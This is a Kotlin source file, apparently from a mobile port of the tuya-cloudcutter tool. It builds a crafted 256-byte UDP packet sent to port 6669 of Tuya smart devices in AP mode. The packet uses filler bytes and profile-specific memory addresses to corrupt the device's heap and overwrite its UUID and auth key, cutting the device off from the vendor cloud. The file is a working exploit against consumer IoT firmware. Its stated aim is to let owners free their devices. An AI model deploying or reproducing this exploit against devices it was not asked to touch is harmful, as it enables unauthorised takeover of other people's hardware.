/*
 * Copyright (c) Kuba Szczodrzyński 2022-9-26.
 */

package io.github.cloudcutter.work.protocol

import io.github.cloudcutter.data.model.ProfileClassic
import io.github.cloudcutter.ext.hexToInt
import io.github.cloudcutter.ext.toAddressBytes
import io.github.cloudcutter.work.protocol.base.BasePacket
import java.nio.ByteBuffer
import java.nio.ByteOrder

/**
 * The "cloudcut" UDP datagram, sent to port 6669 of a device in AP mode.
 * It overwrites the device's UUID and auth key, so that it can't talk to the
 * Tuya cloud anymore, and sets an [ap_ssid] that the device will broadcast
 * after rebooting.
 *
 * The JSON payload is byte-for-byte compatible with tuya-cloudcutter's
 * exploit.py, because the addresses stored in the profiles depend on the exact
 * heap layout of the payload.
 */
data class CloudcutPacket(
	val data: ProfileClassic.Data,
	val chip: String? = null,
	val newUuid: String = "abcd",
	val newAuthKey: String = "",
	val newPskKey: String = "",
) : BasePacket() {

	companion object {
		/** Chips with 4-byte (instead of 3-byte) addresses. */
		private val ADDRESS_LENGTH_4_CHIPS = setOf("RTL8720CF", "RTL8710BN")

		/** Fill byte used by the exploit's heap spray. */
		private const val FILL = 'A'

		/** Total size of the token area, excluding the finish address. */
		private const val TOKEN_SIZE = 68

		/** Size of the packet header in front of the JSON payload. */
		private const val HEADER_SIZE = 16
	}

	private val addressLength: Int
		get() = if (chip?.uppercase() in ADDRESS_LENGTH_4_CHIPS) 4 else 3

	/**
	 * Parse an address and encode it as little-endian bytes with trailing
	 * zeroes removed - exactly what exploit.py does.
	 */
	private fun address(value: String?): ByteArray {
		val raw = value?.hexToInt() ?: return ByteArray(0)
		if (raw == 0) return ByteArray(0)
		return raw.toAddressBytes(addressLength)
	}

	private fun fill(count: Int) = ByteArray(count) { FILL.code.toByte() }

	private fun tokenField(): ByteArray {
		val finish = address(data.addressFinish)
		val token = address(data.addressToken)
		if (token.isEmpty())
			return fill(72) + finish
		val padding = (data.addressTokenPadding ?: 0)
			.coerceIn(0, TOKEN_SIZE)
		return fill(padding) +
			token +
			fill(TOKEN_SIZE - padding) +
			finish
	}

	private fun ssidField(): ByteArray {
		val ssid = address(data.addressSsid)
		if (ssid.isEmpty()) return fill(1)
		// A zero or missing padding value means the default of 4 bytes.
		val padding = data.addressSsidPadding?.takeIf { it != 0 } ?: 4
		return fill(padding) + ssid
	}

	private fun passwdField(): ByteArray? {
		val passwd = address(data.addressPasswd)
		if (passwd.isEmpty()) return null
		// A zero padding value means no padding at all; a missing one is 2.
		val padding = data.addressPasswdPadding ?: 2
		return fill(padding) + passwd
	}

	override fun getJsonFields(): Map<String, ByteArray> {
		val fields = linkedMapOf(
			"auzkey" to newAuthKey.toByteArray(),
			"uuid" to newUuid.toByteArray(),
			"pskKey" to newPskKey.toByteArray(),
			"prod_test" to "false".toByteArray(),
			"ap_ssid" to fill(1),
			"ssid" to ssidField(),
			"token" to tokenField(),
		)
		passwdField()?.let { fields["passwd"] = it }
		return fields
	}

	/** `prod_test` is a JSON boolean, not a string. */
	override fun getRawJsonFields(): Set<String> = setOf("prod_test")

	override fun serialize(): ByteArray {
		val packet = super.serialize()
		// The data gram is exactly 256 bytes long. The base packet leaves the
		// area after the tail zero-filled; exploit.py instead repeats the
		// `address_datagram` word there (a zero word when the profile has no
		// such address - Python's `bytes` is truthy even when all zeros).
		val header = ByteBuffer.wrap(packet, 0, HEADER_SIZE).order(ByteOrder.BIG_ENDIAN)
		header.position(12)
		val datagramEnd = HEADER_SIZE + header.int
		if (datagramEnd >= packet.size) return packet

		val paddingSize = packet.size - datagramEnd
		val word = data.addressDatagram?.hexToInt() ?: 0
		var position = datagramEnd
		repeat(paddingSize % 4) { packet[position++] = FILL.code.toByte() }
		while (position + 4 <= packet.size) {
			repeat(4) { packet[position++] = (word ushr (8 * it)).toByte() }
		}
		return packet
	}

	override fun getCommand(): ByteArray? = null
	override fun getOptions(): ByteArray? = null
}
